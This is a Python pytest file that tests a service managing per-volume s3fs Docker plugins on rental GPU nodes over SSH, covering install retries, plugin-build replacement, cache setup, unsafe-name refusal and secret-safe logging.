    docker_service, executor_info, keypair, monkeypatch, failing_step, local_volume, sibling_volume, volume_removed
):
    # a leftover plugin keeps its 20 GB cache disk on the provider's node until a reboot
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(True, "")))
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))
    if failing_step == "gpu_flags":
        monkeypatch.setattr(
            "services.docker_service.build_gpu_docker_config_for_executor", AsyncMock(side_effect=RuntimeError("gpu"))
        )
    elif failing_step == "docker_run":
        docker_service.rental_docker_client_factory.client.run_container_error = RuntimeError("mount refused")

    payload = _base_create_payload(local_volume=local_volume, external_volume_info=_s3fs_volume_info())
    async with contextlib.AsyncExitStack() as sibling:
        if sibling_volume:
            await sibling.enter_async_context(
                docker_service_module.inflight_creates.starts_with_external_volume(
                    "sibling-pod", docker_service_module.executor_key(payload), sibling_volume
                )
            )
        result = await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)

    assert getattr(result, "failure_step", None) == failing_step
    for command in ("docker volume rm celium-volume-safe", "docker plugin rm s3fs-celium-volume-safe"):
        assert any(command in c for c in ssh_client.commands) is volume_removed


@pytest.mark.asyncio
async def test_a_start_waits_for_the_removal_of_its_volume_by_another_pod(
    docker_service, executor_info, keypair, monkeypatch
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    setup = AsyncMock(return_value=(True, ""))
    monkeypatch.setattr(docker_service, "create_s3fs_volume", setup)
    payload = _base_create_payload(external_volume_info=_s3fs_volume_info())
    node, volume = docker_service_module.executor_key(payload), payload.external_volume_info.name
    creates = docker_service_module.inflight_creates

    async with asyncio.timeout(10):
        async with creates.external_volume_removal("deleted-pod", node, volume) as unused:
            assert unused
            create = asyncio.create_task(_create_as_the_job_runner(docker_service, payload, executor_info, keypair))
            while (node, volume, payload.pod_id) not in creates._external_volume_starts:
                await asyncio.sleep(0)
            await asyncio.sleep(0.05)
            setup.assert_not_awaited()
        result = await create

    assert getattr(result, "failure_step", None) is None
    setup.assert_awaited_once()
    assert not creates._external_volume_starts


@pytest.mark.asyncio
async def test_two_failed_starts_with_one_volume_remove_it(docker_service, executor_info, keypair, monkeypatch):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(True, "")))
    both_run = asyncio.Barrier(2)

    async def refuse(spec):
        await both_run.wait()
        raise RuntimeError("mount refused")

    monkeypatch.setattr(docker_service.rental_docker_client_factory.client, "run_container", refuse)
    node = str(uuid4())
    payloads = [
        _base_create_payload(executor_id=node, pod_id=str(uuid4()), external_volume_info=_s3fs_volume_info())
        for _ in range(2)
    ]

    async with asyncio.timeout(10):
        results = await asyncio.gather(
            *(_create_as_the_job_runner(docker_service, payload, executor_info, keypair) for payload in payloads)
        )

    assert [result.failure_step for result in results] == ["docker_run", "docker_run"]
    assert any("docker plugin rm s3fs-celium-volume-safe" in c for c in ssh_client.commands)


@pytest.mark.asyncio
async def test_edit_create_still_starts_with_a_warning_when_the_volume_does_not_mount(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient(stdout="sysbox:231072:65536")
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    monkeypatch.setattr(docker_service, "create_s3fs_volume", AsyncMock(return_value=(False, "mount error")))
    payload = _base_create_payload(
        is_sysbox=True,
        local_volume="volume_existing",
        external_volume_info=_s3fs_volume_info(),
    )
    # an edit parks the pod's current container first; this node has none
    monkeypatch.setattr("services.docker_service._EditSwap.park", AsyncMock(return_value=None))

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert not isinstance(result, FailedContainerRequest)
    assert ContainerWarningCode.ExternalVolumeFailed in (result.warnings or [])


@pytest.mark.asyncio
async def test_create_s3fs_volume_uses_a_plugin_instance_of_its_own(
    docker_service,
    monkeypatch,
):
    # DAH-2512: one shared plugin instance holds one credential pair and dies on
    # `plugin disable`, taking every other pod's mount on the host with it.
    ssh_client = RecordingSSHClient()
    stream_logs = AsyncMock(return_value=(True, ""))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    alias = "s3fs-celium-volume-safe"
    # An expired deadline, including zero, never starts a new cache window.
    assert "cut -d. -f1 /proc/uptime" not in ssh_client.commands
    assert any(f"--alias {alias} " in command for command in ssh_client.commands)
    assert any(f"plugin set {alias} AWSACCESSKEYID=" in command for command in ssh_client.commands)
    assert any(f"plugin enable {alias}" in command for command in ssh_client.commands)
    assert f"volume create -d {alias} " in stream_logs.await_args.kwargs["command"]
    # the legacy instance is left alone entirely while the create succeeds
    assert not any(
        LEGACY_S3FS_PLUGIN_ALIAS == command.split()[-1] for command in ssh_client.commands
    )
    # the shared instance is only ever enabled, never reconfigured or disabled —
    # that is what used to break every other pod on the host
    forbidden = (
        f"/usr/bin/docker plugin disable {LEGACY_S3FS_PLUGIN_ALIAS} -f",
        f"/usr/bin/docker plugin set {LEGACY_S3FS_PLUGIN_ALIAS} ",
        f"/usr/bin/docker volume create -d {LEGACY_S3FS_PLUGIN_ALIAS} ",
    )
    assert not any(command.startswith(forbidden) for command in ssh_client.commands)


class InstallFailsSSHClient(RecordingSSHClient):
    def __init__(self, install_failures: int, install_stderr: str):
        super().__init__()
        self.install_failures = install_failures
        self.install_stderr = install_stderr

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        if "plugin install" in command and self.install_failures:
            self.install_failures -= 1
            return SimpleNamespace(stdout="", stderr=self.install_stderr, exit_status=1)
        return SimpleNamespace(stdout="", stderr="", exit_status=0)


def _s3fs_install_count(ssh_client) -> int:
    return sum("plugin install" in command for command in ssh_client.commands)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("install_failures", "install_stderr", "expected_installs"),
    [
        # a Docker Hub TLS timeout on the plugin pull (node 72d90b60, 15 Nov) is tried again
        (1, 'failed to do request: Get "https://registry-1.docker.io/v2/": net/http: TLS handshake timeout', 2),
        # the retries stop after two
        (5, "net/http: TLS handshake timeout", 3),
        # an instance already installed for this volume is not pulled again
        (1, "Error response from daemon: plugin s3fs-celium-volume-safe:latest already exists", 1),
    ],
)
async def test_create_s3fs_volume_retries_a_failed_plugin_install(
    docker_service,
    monkeypatch,
    install_failures,
    install_stderr,
    expected_installs,
):
    ssh_client = InstallFailsSSHClient(install_failures, install_stderr)
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))
    monkeypatch.setattr(docker_service_module, "S3FS_PLUGIN_INSTALL_RETRY_WAIT_SECONDS", 0)

    result = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    assert result == (True, "")
    assert _s3fs_install_count(ssh_client) == expected_installs
    # the instance is still configured and enabled after the retried install
    assert any("plugin enable s3fs-celium-volume-safe" in command for command in ssh_client.commands)


class InstalledPluginSSHClient(RecordingSSHClient):
    # answers `plugin inspect` with the installed instance's reference, `docker ps` with the containers holding the
    # volume, `plugin rm` with plugin_rm_exit, every other command with `stdout`
    # `disabled`: the instance was left disabled, so `volume rm` fails (and the volume keeps it in use) until enabled
    # `holders`: the volume's containers, stopped ones too; `running`: only the running ones
    def __init__(
        self, reference: str, stdout: str = "", plugin_rm_exit: int = 0, holders: str = "", disabled=False, running=""
    ):
        super().__init__(stdout=stdout)
        self.reference = reference
        self.plugin_rm_exit = plugin_rm_exit
        self.holders = holders
        self.disabled = disabled
        self.running = running

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        if "plugin inspect --format '{{.PluginReference}}'" in command:
            return SimpleNamespace(stdout=self.reference + "\n", stderr="", exit_status=0)
        if "plugin inspect --format '{{.Enabled}}' s3fs-" in command:
            if not self.reference:
                return SimpleNamespace(stdout="", stderr="no such plugin", exit_status=1)
            return SimpleNamespace(stdout="false\n" if self.disabled else "true\n", stderr="", exit_status=0)
        if command.startswith(("/usr/bin/docker ps -aq --filter volume=", "/usr/bin/docker ps -a --filter volume=")):
            return SimpleNamespace(stdout=self.holders, stderr="", exit_status=0)
        if "docker plugin disable " in command and self.running and " -f" not in command:
            return SimpleNamespace(stdout="", stderr="plugin is in use", exit_status=1)
        if command.startswith("/usr/bin/docker plugin enable "):
            self.disabled = False
        if command.startswith("/usr/bin/docker volume rm ") and self.disabled:
            self.plugin_rm_exit = 1
            return SimpleNamespace(stdout="", stderr="driver s3fs-celium-volume-safe is disabled", exit_status=1)
        if command.startswith("/usr/bin/docker plugin rm "):
            if not self.plugin_rm_exit:
                self.reference = ""
            stderr = "plugin s3fs-celium-volume-safe is in use" if self.plugin_rm_exit else ""
            return SimpleNamespace(stdout="", stderr=stderr, exit_status=self.plugin_rm_exit)
        return SimpleNamespace(stdout=self.stdout, stderr="", exit_status=0)


@pytest.mark.parametrize(
    ("reference", "current"),
    [
        # the mochoa build (s3fs 1.86: retries go out unsigned)
        ("docker.io/mochoa/s3fs-volume-plugin:latest", False),
        (f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", True),
        # `docker plugin create` records the name without the registry
        (docker_service_module.S3FS_PLUGIN_IMAGE, True),
        (f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}-old", False),
    ],
)
def test_only_our_plugin_build_counts_as_current(reference, current):
    plugin_image = docker_service_module.S3FS_PLUGIN_IMAGE
    assert docker_service_module._s3fs_plugin_is_current(reference, plugin_image) is current


@pytest.mark.asyncio
async def test_a_cpu_read_that_times_out_still_mounts_the_x86_plugin(docker_service, monkeypatch):
    ssh_client = InstalledPluginSSHClient("")
    monkeypatch.setattr(docker_service_module, "_run_with_host_timeout", AsyncMock(side_effect=TimeoutError))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    assert is_success is True, message
    installs = [command for command in ssh_client.commands if "plugin install" in command]
    assert len(installs) == 1
    assert f"plugin install {docker_service_module.S3FS_PLUGIN_IMAGE} " in installs[0]


@pytest.mark.asyncio
async def test_an_arm_node_gets_the_arm_plugin_and_loses_the_x86_one(docker_service, monkeypatch):
    # prod 18-22 Dec 2026: the x86 plugin installed on GB10 nodes but never started, so no Volume could be mounted
    ssh_client = InstalledPluginSSHClient(f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", stdout="aarch64\n")
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    assert is_success is True, message
    # the host ends the CPU read itself, so a stalled one cannot hold the rent
    assert ssh_client.commands[0] == "timeout -k 5 10 sh -c 'uname -m'"
    removal = ssh_client.commands.index("/usr/bin/docker plugin rm s3fs-celium-volume-safe")
    installs = [i for i, command in enumerate(ssh_client.commands) if "plugin install" in command]
    assert len(installs) == 1 and installs[0] > removal
    assert f"plugin install {docker_service_module.S3FS_PLUGIN_IMAGE}-arm64 " in ssh_client.commands[installs[0]]


@pytest.mark.asyncio
@pytest.mark.parametrize("removed, disabled", [
    (True, False), (True, True), (False, False),
], ids=["removed", "left_disabled", "removal_fails"])
async def test_an_instance_of_another_build_is_removed_with_its_volume_or_the_rental_fails(
    docker_service, monkeypatch, removed, disabled
):
    # review on #2397: `plugin rm` failed while the old volume kept the instance in use, the install accepted
    # "already exists", and the rental ran on the old build
    ssh_client = InstalledPluginSSHClient(
        "docker.io/mochoa/s3fs-volume-plugin:latest", plugin_rm_exit=0 if removed else 1, disabled=disabled
    )
    stream_logs = AsyncMock(return_value=(True, ""))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    # no container references the volume; its handle goes first, then the instance it held in use
    assert ssh_client.commands[2:7] == [
        "/usr/bin/docker ps -aq --filter volume=celium-volume-safe",
        "/usr/bin/docker plugin enable s3fs-celium-volume-safe",
        "/usr/bin/docker volume rm celium-volume-safe",
        "/usr/bin/docker plugin disable s3fs-celium-volume-safe",
        "/usr/bin/docker plugin rm s3fs-celium-volume-safe",
    ]
    installed = any("plugin install" in command for command in ssh_client.commands)
    if removed:
        assert is_success is True and installed
    else:
        assert is_success is False and "could not be removed" in message and "in use" in message
        assert not installed
        stream_logs.assert_not_awaited()


@pytest.mark.asyncio
@pytest.mark.parametrize("reference, sibling, other_pod_starts", [
    (docker_service_module.S3FS_PLUGIN_IMAGE, "", True),  # another start has the Volume but no container yet
    (docker_service_module.S3FS_PLUGIN_IMAGE, "running pod_next\n", False),
    (docker_service_module.S3FS_PLUGIN_IMAGE, "created pod_next\n", False),  # between Docker create and start
    (docker_service_module.S3FS_PLUGIN_IMAGE, "exited pod_next__prev\n", False),
    (docker_service_module.S3FS_PLUGIN_IMAGE, "exited pod_own2__prev\n", False),
    (docker_service_module.S3FS_PLUGIN_IMAGE, "late", False),  # Docker takes the Volume after the listing
    # a reboot: only the pod's own stopped container has the Volume, whose keys may be new
    (docker_service_module.S3FS_PLUGIN_IMAGE, "", False),
    # review on #2397: that container keeps the volume, so `plugin rm` failed after `disable -f` and the pod came back
    # without its Volume; the old build serves it on
    ("docker.io/mochoa/s3fs-volume-plugin:latest", "", False),
])
async def test_a_start_reuses_the_volume_plugin_only_while_another_pod_needs_it(
    docker_service, executor_info, keypair, monkeypatch, tmp_path, reference, sibling, other_pod_starts
):
    holders = "" if sibling == "late" else "exited pod_own__prev\nexited kept_unmounted_own_123\n" + sibling
    ssh_client = InstalledPluginSSHClient(reference, holders=holders, running=sibling)
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
        reuse_enabled=lambda: other_pod_starts,
        own_names=("pod_own", "kept_unmounted_own_"),
    )

    assert is_success is True
    alias = "s3fs-celium-volume-safe"
    if sibling != "late":
        assert not any(
            c.startswith("/usr/bin/docker volume rm ") or f"plugin rm {alias}" in c for c in ssh_client.commands
        )
    changes = [c for c in ssh_client.commands if "docker plugin" in c and "plugin inspect" not in c]
    if sibling == "late":
        assert len(changes) == 1 and changes[0].endswith(f"docker plugin disable {alias}")
    elif other_pod_starts or sibling:
        assert changes == []
    else:
        assert f"docker plugin disable {alias} -f" in changes[0]
        assert any(f"plugin set {alias} AWSACCESSKEYID=" in c for c in changes)
        assert changes[-1] == f"/usr/bin/docker plugin enable {alias}"
    command = docker_service.execute_and_stream_logs.await_args.kwargs["command"]
    assert f"volume create -d {alias} celium-volume-safe" in command

    if not sibling and not other_pod_starts:
        # Only our parked copies were listed, then another connector starts a pod before the disable arrives.
        other = InstalledPluginSSHClient(reference, holders=holders)
        _patch_create_harness(monkeypatch, docker_service, other)
        payload = _base_create_payload(external_volume_info=_s3fs_volume_info())
        await _create_as_the_job_runner(docker_service, payload, executor_info, keypair)
        hold = Mock(stdout=Mock(readline=AsyncMock(return_value="ready\n")), wait_closed=AsyncMock())
        hold.stdout.at_eof.return_value = False
        other.create_process = AsyncMock(return_value=hold)
        client = docker_service_module.RentalDockerSdkClient(Mock())
        client._run_container_sync = lambda spec, **kwargs: spec.before_start_call()
        await client.run_container(docker_service.rental_docker_client_factory.client.run_specs[0])
        hold.close.assert_called_once()
        attach = other.create_process.await_args.args[0].replace("/proc/1/root/run/", "./")
        inspect = next(c for c in ssh_client.commands if "{{.Enabled}}" in c)
        script = (
            f'{inspect}\nheld="exited:pod_own__prev:aa exited:kept_unmounted_own_123:bb"\n'
            f'users="aa, bb"\n({changes[0]}) || exit 2\n'
            f'(held="$held created:pod_next:cc"; {changes[0]})\n'
            # Docker create already holds the Volume while ps still shows only the parked copies.
            f'(users="$users, cc"; {changes[0]}) && exit 4\n'
            # The last parked copy disappears before the locked read. A sibling takes the Volume just after removal.
            f"(held=; {changes[0]}) && exit 3\n({attach}) </dev/null >/dev/null\n({changes[0]})"
        )
        script = script.replace("/proc/1/root/run/", "./").replace("/usr/bin/docker", "docker")
        stubs = (
            'docker() { case "$2" in -a) echo "$held";; '
            f'inspect) [ "$1" != volume ] || echo {alias};; '
            'rm) if [ -n "$held" ]; then echo "volume is in use - [$users]" >&2; return 1; fi; '
            'echo removed; held=running:pod_next;; '
            'disable) if [ "$4" = -f ]; then echo disabled; else echo "in use by $held"; return 1; fi;; esac; }; '
        )
        result = subprocess.run(["sh", "-c", stubs + script], cwd=tmp_path, capture_output=True)
        assert result.stdout == b"disabled\nremoved\nin use by running:pod_next\n" and result.returncode == 1

        # Even a fresh inspection during Docker create sees only our parked copies. The sibling holds the lock.
        with subprocess.Popen(["sh", "-c", attach], cwd=tmp_path, stdin=subprocess.PIPE, stdout=subprocess.PIPE) as pod:
            assert pod.stdout.readline() == b"ready\n"
            result = subprocess.run(["sh", "-c", stubs + script], cwd=tmp_path, capture_output=True, timeout=5)
            assert result.returncode == 2 and not result.stdout


@pytest.mark.asyncio
async def test_create_s3fs_volume_frees_a_name_held_by_the_legacy_instance(
    docker_service,
    monkeypatch,
):
    # Hosts provisioned before DAH-2512 still hold the volume name under the shared
    # instance, and docker cannot even drop that handle while it is disabled.
    ssh_client = RecordingSSHClient()
    stream_logs = AsyncMock(side_effect=[(False, "volume name must be unique"), (True, "")])
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    assert is_success is True
    assert stream_logs.await_count == 2
    assert ssh_client.commands.index(
        f"/usr/bin/docker plugin enable {LEGACY_S3FS_PLUGIN_ALIAS}"
    ) < ssh_client.commands.index(f"/usr/bin/docker volume rm {volume_info.name}")


@pytest.mark.asyncio
async def test_create_s3fs_volume_refuses_an_unsafe_volume_name(
    docker_service,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    volume_info = ExternalVolumeInfo(
        name=HOSTILE_VOLUME_NAME,
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=0,
    )

    assert is_success is False
    assert ssh_client.commands == []


@pytest.mark.asyncio
async def test_the_cache_disk_is_set_up_between_disable_and_enable(docker_service, monkeypatch):
    # DAH-7320: disable drops the instance's mounts and enable takes the ones that are there
    ssh_client = InstalledPluginSSHClient(f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", stdout="5000\n")
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=time.monotonic() + docker_service_module.S3FS_CACHE_START_SECONDS,
    )

    alias = "s3fs-celium-volume-safe"
    order = [f"docker plugin disable {alias}", "s3fs_cache_ready", f"docker plugin enable {alias}"]
    positions = [next(i for i, c in enumerate(ssh_client.commands) if step in c) for step in order]
    assert positions == sorted(positions)
    # the cache options are the plugin's own (s3fs_volume_plugin/s3fs): in the mount options a Docker restart would
    # bring the cache back on the node's disk
    assert not any("use_cache" in command for command in ssh_client.commands)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("seconds_left", "host_uptime", "deadline"),
    [(50.5, "5000\n", "5050"), (0.5, "5000\n", None), (-1, "5000\n", None), (50.5, "", None)],
)
async def test_the_host_gets_the_cache_deadline_on_its_own_clock(
    docker_service, monkeypatch, seconds_left, host_uptime, deadline
):
    # a setup that hung until the node's next pod sized its disk makes no cache disk; the Volume still comes up
    ssh_client = InstalledPluginSSHClient(f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", stdout=host_uptime)
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
        cache_before=time.monotonic() + seconds_left,
    )

    caches = [command for command in ssh_client.commands if "s3fs_cache_ready" in command]
    assert [command.split(" 2>/dev/null || echo ")[0].split()[-1] for command in caches] == [deadline] * bool(deadline)
    if seconds_left <= 0:
        assert "cut -d. -f1 /proc/uptime" not in ssh_client.commands
    assert success and "docker plugin enable" in ssh_client.commands[-1]


@pytest.mark.asyncio
@pytest.mark.parametrize("hangs", [False, True])
async def test_unreadable_uptime_still_enables_the_volume_without_a_cache(
    docker_service, monkeypatch, hangs
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    monkeypatch.setattr(docker_service_module, "_HOST_READ_TIMEOUT_SECONDS", 0.01)
    open_channel = ssh_client.create_process
    uptime = Mock(wait=asyncio.Event().wait, wait_closed=AsyncMock())

    async def create_process(command):
        if command == "cut -d. -f1 /proc/uptime":
            ssh_client.commands.append(command)
            if hangs:
                return uptime
            raise OSError("channel refused")
        return await open_channel(command)

    monkeypatch.setattr(ssh_client, "create_process", create_process)
    async with asyncio.timeout(5):
        success, _ = await docker_service.create_s3fs_volume(
            ssh_client=ssh_client,
            log_extra={},
            volume_info=_s3fs_volume_info(),
            log_tag="tag",
            sysbox_subuid_base=None,
            cache_before=time.monotonic() + 50,
        )

    assert "cut -d. -f1 /proc/uptime" in ssh_client.commands
    if hangs:
        uptime.close.assert_called_once()
    assert not any("s3fs_cache_ready" in command for command in ssh_client.commands)
    assert success and "docker plugin enable" in ssh_client.commands[-1]


@pytest.mark.asyncio
async def test_remove_s3fs_volume_plugin_removes_only_its_own_instance(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    await docker_service.remove_s3fs_volume_plugin(
        ssh_client=ssh_client, volume_name="celium-volume-safe"
    )

    assert ssh_client.commands == [
        "/usr/bin/docker plugin disable s3fs-celium-volume-safe",
        "/usr/bin/docker plugin rm s3fs-celium-volume-safe",
    ]


def test_only_v2_is_installed_or_enabled_and_only_s3fs_instances_are_disabled_removed_or_reconfigured():
    # disable, rm, set or upgrade on a loopback plugin loses every volume whose backing file is in its rootfs
    source = open(docker_service_module.__file__).read()

    targets = re.findall(r"""docker plugin (?:disable|rm|remove|set|upgrade|push|create) ([^\s"']+)""", source)

    assert set(targets) == {"{plugin_alias}"}
    installed_or_enabled = re.findall(r"""docker plugin (?:install|enable) ([^\s"']+)""", source)
    assert set(installed_or_enabled) == {
        "{plugin_image}",
        "{plugin_alias}",
        "{LEGACY_S3FS_PLUGIN_ALIAS}",
    }
    images = re.findall(r"\bplugin_image = (.+)", source)
    assert images == ["S3FS_PLUGIN_IMAGE_ARM64 if is_arm else S3FS_PLUGIN_IMAGE"]
    assert set(re.findall(r"\bplugin_alias(?:: str)? = (\w+)", source)) == {"_s3fs_plugin_alias"}


@pytest.mark.parametrize("volume_name", ["vloopback", "vloopback-v2", "volume_abc"])
def test_s3fs_plugin_alias_never_names_a_loopback_plugin(volume_name):
    assert not _is_vloopback_driver(_s3fs_plugin_alias(volume_name))


@pytest.mark.asyncio
async def test_remove_s3fs_volume_plugin_ignores_unsafe_volume_name(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    await docker_service.remove_s3fs_volume_plugin(
        ssh_client=ssh_client, volume_name=HOSTILE_VOLUME_NAME
    )

    assert ssh_client.commands == []


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "sysbox_subuid_base,store,expected_options",
    [
        # Sysbox cannot ID-shift a FUSE mount, so s3fs must report the objects as
        # owned by the host uid sysbox maps container root to.
        (231072, {}, "allow_other,umask=0000,uid=231072,gid=231072"),
        (None, {}, "allow_other,umask=0000"),
        # a store other than AWS: without url= s3fs would look for the bucket on AWS
        (
            231072,
            {"endpoint": "https://s3.hippius.com", "region": "decentralized"},
            "allow_other,umask=0000,uid=231072,gid=231072,url=https://s3.hippius.com,use_path_request_style,sigv4,"
            "endpoint=decentralized,parallel_count=32,multipart_size=64",
        ),
    ],
)
async def test_create_s3fs_volume_mount_options(
    docker_service,
    monkeypatch,
    sysbox_subuid_base,
    store,
    expected_options,
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
        **store,
    )

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=sysbox_subuid_base,
        cache_before=0,
    )

    assert any(
        shlex.quote(f"DEFAULT_S3FSOPTS={expected_options}") in command
        for command in ssh_client.commands
    )


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "subuid_file,expected_base",
    [
        ("ubuntu:100000:65536\nsysbox:231072:65536", 231072),
        ("sysbox:231072:1048576", None),
        ("liumuser:100000:65536", None),
        ("", None),
        ("sysbox:not-a-number:65536", None),
    ],
)
async def test_resolve_sysbox_subuid_base(docker_service, subuid_file, expected_base):
    ssh_client = RecordingSSHClient(stdout=subuid_file)

    base = await docker_service.resolve_sysbox_subuid_base(
        ssh_client=ssh_client, log_extra={}
    )

    assert base == expected_base
    # Must read the HOST's file: the ssh session lands inside the executor
    # container, whose own /etc/subuid carries no sysbox entry.
    assert ssh_client.commands == ["cat /proc/1/root/etc/subuid"]


@pytest.mark.asyncio
async def test_create_container_streams_sdk_run_error_details(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    docker_service.rental_docker_client_factory.client.run_container_error = (
        RentalDockerOperationError(
            "Docker SDK run container failed: VolumeDriver.Mount: "
            "error mounting celium-volume-test: Software caused connection abort; "
            "fstype should be s3fs"
        )
    )
    payload = _base_create_payload()

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert result.failure_step == "docker_run"
    streamed_messages = [
        call.args[0] for call in docker_service.stream_log.await_args_list
    ]
    assert "Creating docker container" in streamed_messages
    assert any("VolumeDriver.Mount" in message for message in streamed_messages)
    assert any("fstype should be s3fs" in message for message in streamed_messages)


@pytest.mark.asyncio
async def test_create_container_emits_secret_safe_sdk_operation_logs(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
    caplog,
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=HOSTILE_IMAGE)

    with caplog.at_level(logging.INFO):
        await docker_service.create_container(
            payload=payload,
            executor_info=executor_info,
            keypair=keypair,
            private_key="encrypted-private-key",
        )

    sdk_extras = _sdk_log_extras(caplog)
    succeeded_operations = {
        extra["docker_operation"]
        for extra in sdk_extras
        if extra["operation_status"] == "succeeded"
    }

    assert {
        "login",
        "pull",
        "run_container",
        "exec_create_ssh_bootstrap_script",
        "exec_run_ssh_bootstrap_script",
        "exec_add_authorized_keys",
        "exec_append_environment",
    }.issubset(succeeded_operations)

    run_extra = _sdk_log_extra(
        caplog,
        operation="run_container",
        status="succeeded",
    )
    assert run_extra["host_shell_command"] is False
    assert run_extra["container_name"] == "pod_00000000-0000-0000-0000-0000000000aa"
    assert run_extra["pod_id"] == payload.pod_id
    assert run_extra["image"] == HOSTILE_IMAGE
    assert run_extra["command_argc"] == 2
    assert "Jtd7" not in str(sdk_extras)
    assert sorted(run_extra["environment_keys"]) == [
        "APP_MODE",
        "HOSTILE_ENV",
        "LIUM_VOLUME_PATH",
        "MULTILINE_ENV",
        "NVIDIA_DRIVER_CAPABILITIES",
    ]

    add_key_extra = _sdk_log_extra(
        caplog,
        operation="exec_add_authorized_keys",
        status="succeeded",
    )
    assert add_key_extra["stdin_bytes"] == len(f"{HOSTILE_PUBLIC_KEY}\n".encode())
    assert add_key_extra["stdout_len"] == 0
    assert add_key_extra["stderr_len"] == 0

    serialized = json.dumps(sdk_extras, default=str)
    assert HOSTILE_PASSWORD not in serialized
